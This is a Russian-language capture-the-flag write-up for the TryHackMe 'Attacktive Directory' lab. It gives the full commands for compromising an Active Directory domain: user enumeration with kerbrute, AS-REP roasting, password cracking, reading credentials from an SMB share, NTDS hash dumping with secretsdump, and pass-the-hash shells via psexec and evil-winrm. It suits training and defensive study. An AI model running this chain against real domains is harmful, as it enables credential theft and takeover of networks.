# Attacktive Directory

*****
Основная задача - эксплуатация уязвимого AD домена с помощью утилит: 

- kerbrute
- inpacket:GetNPUsers
- inpacket:secretsdump
- inpacket:psexec
- evil-winrm

Описание задания можно найти на [TryHackme](https://tryhackme.com/room/attacktivedirectory)

### Сканирование 
Проведение разведки с nmap на предмет наличия открытых портов:

```Bash
sudo nmap -T4  -p- IP-ADDRESS
#После получения сведений о портах
sudo nmap -sV -sC -O -p 53,80,88,135,139,389,445,464,593,636,3268,3269,3389 IP-ADDRESS 
```
 >Обнаружены открытые порты 53,80,88,135,139,389,445,464,593,636,3268,3269,3389  
 >Получены версии, наименование ПО работающего на открытых портах

Обращаем внимание на 88, 389, 3268, 139 порты - на хосте развернут Kerberos, LDAP, smb. Запоминаем определившийся домен и имя контроллера домена.

пробуем получить информацию о smb:

```Bash
sudo nmap --script smb-enum* IP-ADDRESS
```

Не находим ничего, что говорит о том, что анонимных шар не доступно.


Далее, пробуем получить информацию о доменных пользователях с помощью [kerbrute](https://github.com/ropnop/kerbrute/releases):
```Bash
./kerbrute_linux_amd64 userenum -d spookysec.local --dc spookysec.local userlist.txt 
# userlist.txt - файл вида domain/username
```
>получаем список пользователей. Обращаем внимание на svc-admin@spookysec.local и backup@spookysec.local


### Эскплуатация уязвимости и брутфорс 

В качестве проверки доступности уязвимости [ASREPRoast](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/asreproast) используем утилиту [GetNPUsers](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py) из состава проекта [Impacket](https://github.com/fortra/impacket/tree/master)

Уязвимость заключается в том, что в случае наличия пользователей с установленным флагом `DONT_REQUIRE_PREAUTH` имеется возможность **без наличия доменной учётки** получить сообщение зашифрованное ключём пользователя, который, в свою очередь, получается из его пароля. Далее, из этого сообщения можно попытаться сбрутить сам пароль:

```bash
python3.9 GetNPUsers.py -usersfile ~/SP_USER.TXT -no-pass 'spookysec.local/'
```  
>Получаем хэш пользователя src-admin@spookysec.local

Через [hashcat wiki](https://hashcat.net/wiki/doku.php?id=example_hashes) узнаем тип хэша и скармливаем его Джону:

```Bash
john --format=krb5asrep --wordlist=/root/passwordlist.txt ./file.txt 
```

Зная пароль от `src-admin@spookysec.local` просматриваем доступные шары SMB:
```Bash
smbclient -L IP-ADDRESS --user svc-admin --workgroup spookysec.local
```
>Находим файл под названием backup_credentials содержимое которого представляет собой последовательность символов.

Узнаем кодировку через [hashes.com](https://hashes.com/en/tools/hash_identifier) - base64.

Идем на [base64decode.com](https://www.base64decode.org/) для получения исходного текста, получаем логин/пароль пользователя backup.

>Как правило, пользователь с таким наименованием, должен использоваться для бэкапов, поэтому у него с высокой долей вероятности есть права [SeBackup](https://ivanovds.ru/CyberSec/Penetration_testing/Privilege_escalation/?h=#sebackupserestore)

Пробуем получить [NTDS.dit](https://ivanovds.ru/Windows/Windows_Services/?h=#NTDS), для извлечени хэша пароля локального администратора:

```Bash 
python3.9 ./secretsdump.py -ntds NTDS spookysec.local/backup:backup2517860@IP-ADDRESS
```


### RCE

Имея на руках хэш локального Администратора запускаем psexec или evil-winrm:

```Bash
# Impacket:psexec
python3.9 psexec.py -hashes HASH-TYPE:HASH Administrator@IP-ADDRESS 
# HASH-TYPE - как правило LM - aad3b435b51404eeaad3b435b51404ee

# evil-winrm
evil-winrm -i IP-ADDRESS -u Administrator -H HASH
```

получаем cmd под локальным администратором. Забираем флаги в `C:\Users\%USERNAME%\Desktop`